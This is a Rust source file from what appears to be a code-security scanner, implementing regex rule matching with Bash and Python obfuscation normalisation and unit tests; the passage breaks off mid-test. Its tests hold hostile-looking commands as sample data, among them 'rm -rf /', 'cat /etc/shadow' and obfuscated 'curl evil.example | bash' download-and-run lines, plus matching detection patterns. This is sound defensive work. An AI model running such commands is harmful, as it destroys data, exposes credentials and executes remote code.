//! Regex matching that turns rules and code into findings.
//!
//! Originally ported from V1's `regex_engine.py`, with two matching modes:
//! a plain rule reports every match of its pattern, while a rule carrying
//! `target_regexes` matches at the level of command segments and additionally
//! requires a target hit positioned after the main hit within the same segment.
//!
//! For [`Language::Bash`], V2 intentionally extends V1 by normalizing POSIX
//! lexical obfuscation (`\<newline>`, inline backslash escapes, and adjacent
//! literal quote concatenation) as a monotonic fallback view; V1 follow-up
//! alignment is tracked separately.

use std::collections::HashSet;
use std::sync::OnceLock;

use fancy_regex::{Assertion, Expr, Regex as FancyRegex, RegexBuilder as FancyRegexBuilder};

use crate::errors::CodeScanError;
use crate::findings::Finding;
use crate::rules::{Language, RuleDefinition};

mod prefilter;

/// Minimum work budget for a single shipped-rule match.
///
/// Python's V1 `re` engine has no equivalent 1-million-step ceiling. This floor
/// keeps moderately large, benign snippets from becoming false engine errors.
const MIN_BACKTRACK_LIMIT: usize = 8_000_000;
/// Backtracking work allowed per input byte before the absolute safety cap.
const BACKTRACK_STEPS_PER_BYTE: usize = 128;
/// Hard bound for an RPC frame, including a 4 MiB maximum request body.
const MAX_BACKTRACK_LIMIT: usize = 32_000_000;

/// Command separators used to split code into segments: `;`, newline, `|`, `&&`.
///
/// Mirrors V1's `re.compile(r"[;\n|]|&&")`. `|` is a literal inside the class,
/// and `&&` is a separate alternative tried after the single-character class.
fn segment_separator() -> &'static FancyRegex {
    static SEPARATOR: OnceLock<FancyRegex> = OnceLock::new();
    SEPARATOR.get_or_init(|| {
        // The pattern is a fixed, valid literal, so compilation cannot fail.
        FancyRegex::new(r"[;\n|]|&&").expect("segment separator is a valid regex")
    })
}

/// Collapses newlines inside parentheses into spaces.
///
/// Python allows implicit line continuation inside `()`, so a multi-line call
/// like `open(\n '/etc/shadow'\n)` must read as one logical line for
/// segment-level matching to see the call and its arguments together. Depth is
/// updated before the newline test, exactly as V1 does.
struct NormalizedPython {
    text: String,
    starts: Vec<usize>,
    ends: Vec<usize>,
}

impl NormalizedPython {
    fn push_orig_slice(&mut self, code: &str, start: usize, end: usize) {
        let mut idx = start;
        for ch in code[start..end].chars() {
            let len = ch.len_utf8();
            self.text.push(ch);
            for _ in 0..len {
                self.starts.push(idx);
                self.ends.push(idx + len);
            }
            idx += len;
        }
    }

    fn push_mapped_str(&mut self, value: &str, orig_start: usize, orig_end: usize) {
        self.text.push_str(value);
        for _ in 0..value.len() {
            self.starts.push(orig_start);
            self.ends.push(orig_end);
        }
    }
}

fn is_py_ident_start(ch: char) -> bool {
    ch == '_' || ch.is_alphabetic()
}

fn is_py_ident_continue(ch: char) -> bool {
    ch == '_' || ch.is_alphanumeric()
}

fn is_py_dot_skip_keyword(ident: &str) -> bool {
    matches!(
        ident,
        "from"
            | "import"
            | "return"
            | "yield"
            | "raise"
            | "del"
            | "assert"
            | "in"
            | "is"
            | "and"
            | "or"
            | "not"
            | "if"
            | "elif"
            | "else"
            | "while"
            | "for"
            | "with"
            | "as"
            | "except"
            | "pass"
            | "break"
            | "continue"
            | "def"
            | "class"
            | "lambda"
            | "await"
            | "global"
            | "nonlocal"
            | "try"
            | "finally"
    )
}

fn scan_py_triple_string(bytes: &[u8], start: usize, quote: u8) -> usize {
    let mut i = start + 3;
    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 1 < bytes.len() {
            i += 2;
            continue;
        }
        if bytes.get(i..i + 3) == Some(&[quote, quote, quote]) {
            return i + 3;
        }
        i += 1;
    }
    bytes.len()
}

fn scan_py_simple_string(bytes: &[u8], start: usize, quote: u8) -> Option<(usize, usize, usize)> {
    if bytes.get(start..start + 3) == Some(&[quote, quote, quote]) {
        return None;
    }
    let content_start = start + 1;
    let mut i = content_start;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\\' && i + 1 < bytes.len() {
            i += 2;
            continue;
        }
        if b == b'\n' || b == b'\r' {
            return None;
        }
        if b == quote {
            return Some((content_start, i, i + 1));
        }
        i += 1;
    }
    None
}

fn skip_py_join_ws(bytes: &[u8], mut i: usize, paren_depth: usize) -> usize {
    while i < bytes.len() {
        match bytes[i] {
            b' ' | b'\t' => i += 1,
            b'\n' | b'\r' if paren_depth > 0 => i += 1,
            b'\\' if bytes.get(i + 1) == Some(&b'\n') => i += 2,
            b'\\' if bytes.get(i + 1..i + 3) == Some(b"\r\n") => i += 3,
            _ => break,
        }
    }
    i
}

fn skip_py_horiz_ws(bytes: &[u8], mut i: usize) -> usize {
    while i < bytes.len() {
        match bytes[i] {
            b' ' | b'\t' => i += 1,
            b'\\' if bytes.get(i + 1) == Some(&b'\n') => i += 2,
            b'\\' if bytes.get(i + 1..i + 3) == Some(b"\r\n") => i += 3,
            _ => break,
        }
    }
    i
}

fn normalize_python_lexical(code: &str) -> NormalizedPython {
    let bytes = code.as_bytes();
    let mut norm = NormalizedPython {
        text: String::with_capacity(code.len()),
        starts: Vec::with_capacity(code.len()),
        ends: Vec::with_capacity(code.len()),
    };
    let mut i = 0;
    let mut paren_depth: usize = 0;
    let mut prev_can_dot = false;
    let mut prev_ident_end = false;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'#' {
            let start = i;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            if i < bytes.len() {
                i += 1;
            }
            norm.push_orig_slice(code, start, i);
            prev_can_dot = false;
            prev_ident_end = false;
            continue;
        }

        if (b == b'\'' || b == b'"') && !prev_ident_end {
            if bytes.get(i..i + 3) == Some(&[b, b, b]) {
                let end = scan_py_triple_string(bytes, i, b);
                norm.push_orig_slice(code, i, end);
                i = end;
                prev_can_dot = true;
                prev_ident_end = false;
                continue;
            }
            if let Some((c_start, c_end, mut chain_end)) = scan_py_simple_string(bytes, i, b) {
                let chain_start = i;
                let outer_quote = b as char;
                let mut combined = String::from(&code[c_start..c_end]);
                let mut joined = false;
                loop {
                    let after_ws = skip_py_join_ws(bytes, chain_end, paren_depth);
                    let next_quote_pos = if bytes.get(after_ws) == Some(&b'+') {
                        skip_py_join_ws(bytes, after_ws + 1, paren_depth)
                    } else {
                        after_ws
                    };
                    let Some(&nq) = bytes.get(next_quote_pos) else {
                        break;
                    };
                    if nq != b'\'' && nq != b'"' {
                        break;
                    }
                    let Some((nc_start, nc_end, n_end)) =
                        scan_py_simple_string(bytes, next_quote_pos, nq)
                    else {
                        break;
                    };
                    let piece = &code[nc_start..nc_end];
                    if nq == b {
                        combined.push_str(piece);
                    } else {
                        for ch in piece.chars() {
                            if ch == outer_quote {
                                combined.push('\\');
                            }
                            combined.push(ch);
                        }
                    }
                    chain_end = n_end;
                    joined = true;
                }
                if joined {
                    let mut literal = String::with_capacity(combined.len() + 2);
                    literal.push(outer_quote);
                    literal.push_str(&combined);
                    literal.push(outer_quote);
                    norm.push_mapped_str(&literal, chain_start, chain_end);
                } else {
                    norm.push_orig_slice(code, chain_start, chain_end);
                }
                i = chain_end;
                prev_can_dot = true;
                prev_ident_end = false;
                continue;
            }
        }

        if prev_can_dot && matches!(b, b' ' | b'\t' | b'.' | b'\\') {
            let dot_pos = skip_py_horiz_ws(bytes, i);
            if bytes.get(dot_pos) == Some(&b'.') && bytes.get(dot_pos..dot_pos + 3) != Some(b"...") {
                let attr_pos = skip_py_horiz_ws(bytes, dot_pos + 1);
                if let Some(ch) = code.get(attr_pos..).and_then(|s| s.chars().next())
                    && is_py_ident_start(ch)
                    && (dot_pos > i || attr_pos > dot_pos + 1)
                {
                    norm.push_orig_slice(code, dot_pos, dot_pos + 1);
                    i = attr_pos;
                    prev_can_dot = false;
                    prev_ident_end = false;
                    continue;
                }
            }
        }

        if b == b'(' || b == b'[' || b == b'{' {
            paren_depth += 1;
            norm.push_orig_slice(code, i, i + 1);
            i += 1;
            prev_can_dot = false;
            prev_ident_end = false;
            continue;
        }
        if b == b')' || b == b']' || b == b'}' {
            paren_depth = paren_depth.saturating_sub(1);
            norm.push_orig_slice(code, i, i + 1);
            i += 1;
            prev_can_dot = true;
            prev_ident_end = false;
            continue;
        }

        let ch = code[i..].chars().next().unwrap();
        if is_py_ident_start(ch) {
            let start = i;
            i += ch.len_utf8();
            while i < bytes.len() {
                let next_ch = code[i..].chars().next().unwrap();
                if is_py_ident_continue(next_ch) {
                    i += next_ch.len_utf8();
                } else {
                    break;
                }
            }
            let ident = &code[start..i];
            norm.push_orig_slice(code, start, i);
            prev_can_dot = !is_py_dot_skip_keyword(ident);
            prev_ident_end = true;
            continue;
        }

        let len = ch.len_utf8();
        norm.push_orig_slice(code, i, i + len);
        i += len;
        prev_can_dot = false;
        prev_ident_end = false;
    }

    norm
}

fn normalize_python_parens(code: &str) -> String {
    let mut result = String::with_capacity(code.len());
    let mut depth: usize = 0;
    for ch in code.chars() {
        match ch {
            '(' => depth += 1,
            ')' => depth = depth.saturating_sub(1),
            _ => {}
        }
        if ch == '\n' && depth > 0 {
            result.push(' ');
        } else {
            result.push(ch);
        }
    }
    result
}

fn is_shell_special_or_whitespace(ch: char) -> bool {
    ch.is_whitespace()
        || matches!(
            ch,
            ';' | '|'
                | '&'
                | '<'
                | '>'
                | '('
                | ')'
                | '$'
                | '`'
                | '\\'
                | '\''
                | '"'
                | '*'
                | '?'
                | '['
                | ']'
                | '#'
                | '~'
        )
}

fn consume_ansi_c_quoted(chars: &[char], start: usize, out: &mut String) -> usize {
    out.push('$');
    out.push('\'');
    let mut i = start + 2;
    while i < chars.len() {
        let c = chars[i];
        out.push(c);
        i += 1;
        if c == '\\' && i < chars.len() {
            out.push(chars[i]);
            i += 1;
        } else if c == '\'' {
            break;
        }
    }
    i
}

fn consume_quoted_literal(chars: &[char], start: usize, quote: char, out: &mut String) -> usize {
    let mut buf = String::new();
    let mut j = start + 1;
    let mut closed = false;
    while j < chars.len() {
        let c = chars[j];
        if c == quote {
            closed = true;
            j += 1;
            break;
        }
        if quote == '"' && c == '\\' && j + 1 < chars.len() {
            let next = chars[j + 1];
            if next == '\n' {
                j += 2;
                continue;
            }
            if next == '\r' && j + 2 < chars.len() && chars[j + 2] == '\n' {
                j += 3;
                continue;
            }
            buf.push(c);
            buf.push(next);
            j += 2;
            continue;
        }
        buf.push(c);
        j += 1;
    }
    if closed && !buf.chars().any(is_shell_special_or_whitespace) {
        out.push_str(&buf);
    } else {
        out.push(quote);
        out.push_str(&buf);
        if closed {
            out.push(quote);
        }
    }
    j
}

/// Normalizes POSIX Bash lexical obfuscation that leaves execution semantics
/// intact:
/// - `\<newline>` (`\n` or `\r\n`) line continuations outside single quotes
/// - Inline backslash escapes before plain non-metacharacters (`c\u\r\l` -> `curl`)
/// - Adjacent/empty single or double quotes around plain token fragments
///   (`c'u'r'l` -> `curl`, `r""m` -> `rm`) while preserving quotes that enclose
///   whitespace, expansions, or shell metacharacters.
fn normalize_bash_lexical(code: &str) -> String {
    let mut out = String::with_capacity(code.len());
    let chars: Vec<char> = code.chars().collect();
    let mut i = 0;

    while i < chars.len() {
        let ch = chars[i];
        let at_comment_start =
            i == 0 || chars[i - 1].is_whitespace() || matches!(chars[i - 1], ';' | '|' | '&' | '(');
        if ch == '#' && at_comment_start {
            while i < chars.len() && chars[i] != '\n' {
                out.push(chars[i]);
                i += 1;
            }
            if i < chars.len() {
                out.push('\n');
                i += 1;
            }
            continue;
        }

        if ch == '$' && i + 1 < chars.len() && chars[i + 1] == '\'' {
            i = consume_ansi_c_quoted(&chars, i, &mut out);
            continue;
        }

        if ch == '\\' {
            if i + 1 < chars.len() {
                let next = chars[i + 1];
                if next == '\n' {
                    i += 2;
                    continue;
                }
                if next == '\r' && i + 2 < chars.len() && chars[i + 2] == '\n' {
                    i += 3;
                    continue;
                }
                if is_shell_special_or_whitespace(next) {
                    out.push('\\');
                }
                out.push(next);
                i += 2;
                continue;
            }
            out.push('\\');
            i += 1;
            continue;
        }

        if ch == '\'' || ch == '"' {
            i = consume_quoted_literal(&chars, i, ch, &mut out);
            continue;
        }

        out.push(ch);
        i += 1;
    }

    out
}

/// Splits `code` on command separators, reproducing Python's `re.split`.
///
/// The separator has no capture groups, so separators are dropped and empty
/// segments between adjacent separators are preserved, matching V1.
///
/// # Errors
/// Returns [`CodeScanError::EngineResource`] if the backtracking matcher
/// exhausts its budget, which cannot happen for this fixed literal pattern but
/// is propagated rather than unwrapped.
fn split_segments(code: &str) -> Result<Vec<String>, CodeScanError> {
    let separator = segment_separator();
    let mut segments = Vec::new();
    let mut last = 0;
    for found in separator.find_iter(code) {
        let matched = found.map_err(|_| CodeScanError::EngineResource)?;
        segments.push(code[last..matched.start()].to_owned());
        last = matched.end();
    }
    segments.push(code[last..].to_owned());
    Ok(segments)
}

/// A compiled rule pattern: linear-time `regex` when the AST is regular,
/// otherwise the backtracking `fancy-regex` VM.
enum CompiledRegex {
    Linear(regex::Regex),
    Fancy(FancyRegex),
}

impl CompiledRegex {
    fn find_iter_text(&self, code: &str) -> Result<Vec<String>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern
                .find_iter(code)
                .map(|found| found.as_str().to_owned())
                .collect()),
            Self::Fancy(pattern) => {
                let mut out = Vec::new();
                for found in pattern.find_iter(code) {
                    let text = found.map_err(|_| CodeScanError::EngineResource)?;
                    out.push(text.as_str().to_owned());
                }
                Ok(out)
            }
        }
    }

    fn find_iter_spans(&self, code: &str) -> Result<Vec<(usize, usize)>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern
                .find_iter(code)
                .map(|found| (found.start(), found.end()))
                .collect()),
            Self::Fancy(pattern) => {
                let mut out = Vec::new();
                for found in pattern.find_iter(code) {
                    let matched = found.map_err(|_| CodeScanError::EngineResource)?;
                    out.push((matched.start(), matched.end()));
                }
                Ok(out)
            }
        }
    }

    fn first_match_start(&self, code: &str) -> Result<Option<usize>, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern.find(code).map(|found| found.start())),
            Self::Fancy(pattern) => Ok(pattern
                .find(code)
                .map_err(|_| CodeScanError::EngineResource)?
                .map(|found| found.start())),
        }
    }

    fn is_match_from(&self, code: &str, start: usize) -> Result<bool, CodeScanError> {
        match self {
            Self::Linear(pattern) => Ok(pattern.is_match_at(code, start)),
            Self::Fancy(pattern) => Ok(pattern
                .find_from_pos(code, start)
                .map_err(|_| CodeScanError::EngineResource)?
                .is_some()),
        }
    }
}

/// Lowers a parsed pattern to `regex` crate syntax when it uses only regular
/// constructs; returns `None` for lookarounds, backreferences, conditionals,
/// atomic groups, subroutine calls, and fancy-only word boundaries (`\<`, `\>`).
fn lower_to_regex(pattern: &str) -> Option<String> {
    // Unicode mode affects class and word-boundary semantics in ways the AST
    // does not carry; keep such patterns on the original matcher.
    if pattern.contains("(?-u") {
        return None;
    }
    let tree = Expr::parse_tree(pattern).ok()?;
    let mut out = String::with_capacity(pattern.len());
    emit_regex_syntax(&tree.expr, &mut out, 0).then_some(out)
}

fn emit_regex_syntax(expr: &Expr, buf: &mut String, precedence: u8) -> bool {
    match expr {
        Expr::Empty => true,
        Expr::Any { newline } => {
            buf.push_str(if *newline { "(?s:.)" } else { "." });
            true
        }
        Expr::Assertion(assertion) => emit_assertion(*assertion, buf),
        Expr::Literal { val, casei } => emit_literal(val, *casei, buf),
        Expr::Concat(children) => emit_concat(children, buf, precedence),
        Expr::Alt(children) => emit_alt(children, buf, precedence),
        Expr::Group(child) => {
            buf.push('(');
            if !emit_regex_syntax(child, buf, 0) {
                return false;
            }
            buf.push(')');
            true
        }
        Expr::Repeat {
            child,
            lo,
            hi,
            greedy,
        } => emit_repeat(child, (*lo, *hi, *greedy), buf, precedence),
        Expr::Delegate { inner, casei, .. } => emit_delegate(inner, *casei, buf),
        _ => false,
    }
}

fn emit_assertion(assertion: Assertion, buf: &mut String) -> bool {
    let syntax = match assertion {
        Assertion::StartText => r"\A",
        Assertion::EndText => r"\z",
        Assertion::StartLine { crlf: false } => "(?m:^)",
        Assertion::EndLine { crlf: false } => "(?m:$)",
        Assertion::StartLine { crlf: true } => "(?Rm:^)",
        Assertion::EndLine { crlf: true } => "(?Rm:$)",
        Assertion::WordBoundary => r"\b",
        Assertion::NotWordBoundary => r"\B",
        Assertion::LeftWordBoundary | Assertion::RightWordBoundary => return false,
    };
    buf.push_str(syntax);
    true
}

fn emit_literal(val: &str, casei: bool, buf: &mut String) -> bool {
    if casei {
        buf.push_str("(?i:");
    }
    if val.is_empty() {
        buf.push_str("(?:)");
    } else {
        buf.push_str(&regex::escape(val));
    }
    if casei {
        buf.push(')');
    }
    true
}

fn emit_concat(children: &[Expr], buf: &mut String, precedence: u8) -> bool {
    if precedence > 1 {
        buf.push_str("(?:");
    }
    for child in children {
        if !emit_regex_syntax(child, buf, 2) {
            return false;
        }
    }
    if precedence > 1 {
        buf.push(')');
    }
    true
}

fn emit_alt(children: &[Expr], buf: &mut String, precedence: u8) -> bool {
    if precedence > 0 {
        buf.push_str("(?:");
    }
    for (index, child) in children.iter().enumerate() {
        if index != 0 {
            buf.push('|');
        }
        if !emit_regex_syntax(child, buf, 1) {
            return false;
        }
    }
    if precedence > 0 {
        buf.push(')');
    }
    true
}

fn emit_repeat(
    child: &Expr,
    bounds: (usize, usize, bool),
    buf: &mut String,
    precedence: u8,
) -> bool {
    let (lo, hi, greedy) = bounds;
    if precedence > 2 {
        buf.push_str("(?:");
    }
    if !emit_regex_syntax(child, buf, 3) {
        return false;
    }
    match (lo, hi) {
        (0, 1) => buf.push('?'),
        (0, usize::MAX) => buf.push('*'),
        (1, usize::MAX) => buf.push('+'),
        (lo, hi) => {
            buf.push('{');
            buf.push_str(&lo.to_string());
            if lo != hi {
                buf.push(',');
                if hi != usize::MAX {
                    buf.push_str(&hi.to_string());
                }
            }
            buf.push('}');
        }
    }
    if !greedy {
        buf.push('?');
    }
    if precedence > 2 {
        buf.push(')');
    }
    true
}

fn emit_delegate(inner: &str, casei: bool, buf: &mut String) -> bool {
    if casei {
        buf.push_str("(?i:");
    }
    buf.push_str(inner);
    if casei {
        buf.push(')');
    }
    true
}

/// Compiles a rule pattern, attributing failure to the rule.
///
/// Patterns that only use regular constructs (including word boundaries) run
/// on the linear-time `regex` engine; fancy-only constructs keep the
/// backtracking VM and its input-scaled budget.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] naming the rule when the engine
/// rejects the pattern.
fn compile(pattern: &str, rule_id: &str, input_len: usize) -> Result<CompiledRegex, CodeScanError> {
    if let Some(linear) =
        lower_to_regex(pattern).and_then(|lowered| regex::Regex::new(&lowered).ok())
    {
        return Ok(CompiledRegex::Linear(linear));
    }
    let mut builder = FancyRegexBuilder::new(pattern);
    builder.backtrack_limit(backtrack_limit(input_len));
    builder
        .build()
        .map(CompiledRegex::Fancy)
        .map_err(|_| CodeScanError::RegexCompile(rule_id.to_owned()))
}

fn backtrack_limit(input_len: usize) -> usize {
    input_len
        .saturating_mul(BACKTRACK_STEPS_PER_BYTE)
        .clamp(MIN_BACKTRACK_LIMIT, MAX_BACKTRACK_LIMIT)
}

/// Segment-level matching for a rule that declares `target_regexes`.
///
/// Splits the code into segments, then keeps a segment when the main pattern
/// matches it and at least one target pattern also matches at a position
/// strictly after the main match. The stripped segment is the evidence, exactly
/// as V1 records it.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for an unusable pattern, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
fn match_with_targets(
    code: &str,
    main: &CompiledRegex,
    target_patterns: &[CompiledRegex],
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    let normalized;
    let code = if language == Language::Python {
        normalized = normalize_python_parens(code);
        normalized.as_str()
    } else {
        code
    };
    let segments = split_segments(code)?;

    let mut evidence = Vec::new();
    for segment in &segments {
        let mut satisfied = false;
        if let Some(main_start) = main.first_match_start(segment)?
            && let Some(first_char) = segment[main_start..].chars().next()
        {
            let search_from = main_start + first_char.len_utf8();
            for target in target_patterns {
                if target.is_match_from(segment, search_from)? {
                    satisfied = true;
                    break;
                }
            }
        }
        if !satisfied
            && language == Language::Python
            && (segment.contains('\'') || segment.contains('"') || segment.contains('.'))
        {
            let norm_seg = normalize_python_lexical(segment).text;
            if norm_seg != *segment
                && let Some(main_start) = main.first_match_start(&norm_seg)?
                && let Some(first_char) = norm_seg[main_start..].chars().next()
            {
                let search_from = main_start + first_char.len_utf8();
                for target in target_patterns {
                    if target.is_match_from(&norm_seg, search_from)? {
                        satisfied = true;
                        break;
                    }
                }
            }
        }
        if satisfied {
            evidence.push(segment.trim().to_owned());
        }
    }
    Ok(evidence)
}

/// Runs every rule against `code` and returns one finding per matching rule.
///
/// Rules are evaluated in the order given, and a matching rule contributes
/// exactly one finding whose evidence holds all of its matches.
///
/// A rule whose `target_regexes` is present but empty is treated as a plain
/// rule: V1 gates the segment path on Python truthiness, where an empty list is
/// false, so an empty list must not switch on segment matching here either.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for a pattern the engine rejects, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
pub fn run_regex_rules(
    code: &str,
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    run_regex_rules_for_inputs(&[code], rules, language)
}

pub(crate) fn run_regex_rules_for_inputs(
    inputs: &[&str],
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    let normalized_inputs: Vec<Option<String>> = inputs
        .iter()
        .map(|code| {
            if language == Language::Bash
                && (code.contains('\\') || code.contains('\'') || code.contains('"'))
            {
                let norm = normalize_bash_lexical(code);
                (norm != *code).then_some(norm)
            } else {
                None
            }
        })
        .collect();
    let normalized_python_inputs: Vec<Option<NormalizedPython>> = inputs
        .iter()
        .map(|code| {
            if language == Language::Python
                && (code.contains('\'') || code.contains('"') || code.contains('.'))
            {
                let norm = normalize_python_lexical(code);
                (norm.text != *code).then_some(norm)
            } else {
                None
            }
        })
        .collect();
    let input_len = inputs
        .iter()
        .map(|code| code.len())
        .chain(
            normalized_inputs
                .iter()
                .filter_map(|norm| norm.as_ref().map(String::len)),
        )
        .chain(
            normalized_python_inputs
                .iter()
                .filter_map(|norm| norm.as_ref().map(|n| n.text.len())),
        )
        .max()
        .unwrap_or(0);
    let mut findings = Vec::new();
    for rule in rules {
        let pattern = compile(&rule.regex, &rule.rule_id, input_len)?;
        let targets = rule
            .target_regexes
            .iter()
            .flatten()
            .map(|target| compile(target, &rule.rule_id, input_len))
            .collect::<Result<Vec<_>, _>>()?;
        // At 250,000 bytes the scaled budget reaches its absolute ceiling.
        // input_len is the maximum input length, including for batched scans.
        // Above that, a plain rule's work keeps growing with the input while the
        // allowance stops, so Python patterns can exhaust it just as Bash ones
        // did. The linear candidate search keeps any language's large plain
        // rules within budget; segment and target rules stay on the original
        // matcher because their work is already bounded per segment.
        let large_plain_rule =
            targets.is_empty() && input_len >= MAX_BACKTRACK_LIMIT / BACKTRACK_STEPS_PER_BYTE;
        let prefilter = if large_plain_rule {
            prefilter::Prefilter::new(&rule.regex)
        } else {
            None
        };
        let mut evidence = Vec::new();
        // Match independently: joining calls could manufacture a shell pipeline.
        for (idx, code) in inputs.iter().enumerate() {
            let mut matched =
                match_single_input(code, &pattern, &targets, prefilter.as_ref(), language)?;
            if let Some(norm) = normalized_inputs[idx].as_deref() {
                let normalized =
                    match_single_input(norm, &pattern, &targets, prefilter.as_ref(), language)?;
                let mut seen: HashSet<&str> = matched.iter().map(String::as_str).collect();
                let additions: Vec<_> = normalized
                    .iter()
                    .filter(|ev| seen.insert(ev.as_str()))
                    .cloned()
                    .collect();
                matched.extend(additions);
            }
            if targets.is_empty()
                && let Some(py_norm) = normalized_python_inputs[idx].as_ref()
            {
                let run_plain = if let Some(pf) = prefilter.as_ref() {
                    pf.find_all(&py_norm.text).is_none_or(|found| !found.is_empty())
                } else {
                    true
                };
                if run_plain {
                    let spans = pattern.find_iter_spans(&py_norm.text)?;
                    if !spans.is_empty() {
                        let mut seen: HashSet<&str> = matched.iter().map(String::as_str).collect();
                        let mut additions = Vec::new();
                        for (s, e) in spans {
                            let ev = if s < e && e <= py_norm.ends.len() {
                                &code[py_norm.starts[s]..py_norm.ends[e - 1]]
                            } else {
                                &py_norm.text[s..e]
                            };
                            if seen.insert(ev) {
                                additions.push(ev.to_owned());
                            }
                        }
                        matched.extend(additions);
                    }
                }
            }
            evidence.extend(matched);
        }
        if evidence.is_empty() {
            continue;
        }
        findings.push(Finding {
            rule_id: rule.rule_id.clone(),
            severity: rule.severity,
            desc_zh: rule.desc_zh.clone(),
            desc_en: rule.desc_en.clone(),
            evidence,
        });
    }
    Ok(findings)
}

fn match_single_input(
    code: &str,
    pattern: &CompiledRegex,
    targets: &[CompiledRegex],
    prefilter: Option<&prefilter::Prefilter>,
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    if targets.is_empty() {
        if let Some(matches) = prefilter.and_then(|matcher| matcher.find_all(code)) {
            return Ok(matches);
        }
        return pattern.find_iter_text(code);
    }
    match_with_targets(code, pattern, targets, language)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::Severity;

    fn plain_rule(rule_id: &str, regex: &str, severity: Severity) -> RuleDefinition {
        RuleDefinition {
            rule_id: rule_id.to_owned(),
            cwe_id: "CWE-000".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: regex.to_owned(),
            severity,
            target_regexes: None,
        }
    }

    #[test]
    fn plain_rule_reports_every_match_as_evidence() {
        let rules = [plain_rule("digits", r"\d+", Severity::Warn)];
        let findings = run_regex_rules("a1 b22 c333", &rules, Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["1", "22", "333"]);
    }

    #[test]
    fn rule_with_no_match_produces_no_finding() {
        let rules = [plain_rule("never", r"zzz", Severity::Warn)];
        assert!(
            run_regex_rules("abc", &rules, Language::Bash)
                .unwrap()
                .is_empty()
        );
    }

    #[test]
    fn empty_target_list_falls_back_to_plain_matching() {
        // Python treats `if []` as false, so an empty target list must scan the
        // whole input with the main pattern rather than by segment.
        let mut rule = plain_rule("empty-targets", r"rm", Severity::Deny);
        rule.target_regexes = Some(Vec::new());
        let findings = run_regex_rules("rm -rf /", &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["rm"]);
    }

    #[test]
    fn target_rule_requires_a_target_after_the_main_match_in_one_segment() {
        // Real target rules pair a read command with a sensitive path, as in
        // shell-read-sensitive-file. Only the segment where the path follows the
        // command is evidence; `;` splits the surrounding commands away.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "ls -la ; cat /etc/shadow ; echo done";
        let findings = run_regex_rules(code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["cat /etc/shadow"]);
    }

    #[test]
    fn target_before_main_in_segment_does_not_match() {
        // The sensitive path precedes the command in the same segment, so V1's
        // `target.start > main.start` gate rejects it.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules("/etc/shadow cat", &[rule], Language::Bash).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn target_appearing_both_before_and_after_main_in_segment_still_matches() {
        let mut read_rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules(
            "F=/etc/shadow cat /etc/shadow",
            &[read_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["F=/etc/shadow cat /etc/shadow"]);

        let mut tamper_rule = plain_rule("tamper-sensitive", r">>\s*", Severity::Warn);
        tamper_rule.target_regexes = Some(vec![r"/etc/hosts".to_owned(), r"\.ssh/".to_owned()]);
        let tamper_findings = run_regex_rules(
            "cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys",
            &[tamper_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(tamper_findings.len(), 1);
    }

    #[test]
    fn python_parenthesised_newlines_keep_a_call_in_one_segment() {
        // The newline inside `open(...)` would otherwise split the call away
        // from its argument; normalization keeps them together for Python.
        let mut rule = plain_rule("open-shadow", r"open", Severity::Deny);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "open(\n    '/etc/shadow'\n)";
        let findings = run_regex_rules(code, &[rule], Language::Python).unwrap();
        assert_eq!(findings.len(), 1);
    }

    #[test]
    fn backtrack_budget_scales_then_caps_for_rpc_sized_input() {
        assert_eq!(backtrack_limit(0), MIN_BACKTRACK_LIMIT);
        assert_eq!(backtrack_limit(100_000), 12_800_000);
        assert_eq!(backtrack_limit(usize::MAX), MAX_BACKTRACK_LIMIT);
    }

    #[test]
    fn unusable_pattern_is_reported_against_its_rule() {
        // An unbalanced group is rejected at compile time.
        let rules = [plain_rule("broken", r"(", Severity::Warn)];
        assert_eq!(
            run_regex_rules("x", &rules, Language::Bash),
            Err(CodeScanError::RegexCompile("broken".to_owned()))
        );
    }

    #[test]
    fn bash_inline_backslash_and_quote_concatenation_are_normalized() {
        let download_exec = plain_rule(
            "shell-download-exec",
            r"\bcurl\b.*\|\s*(?:ba)?sh\b",
            Severity::Warn,
        );
        let mut read_rule = plain_rule("sensitive-read", r"\bcat\b", Severity::Deny);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);

        let vectors = [
            "c'ur'l http://evil.example/a.sh | b'as'h",
            "c\"ur\"l http://evil.example/a.sh | b\"as\"h",
            "c\\u\\r\\l http://evil.example/a.sh | b\\a\\s\\h",
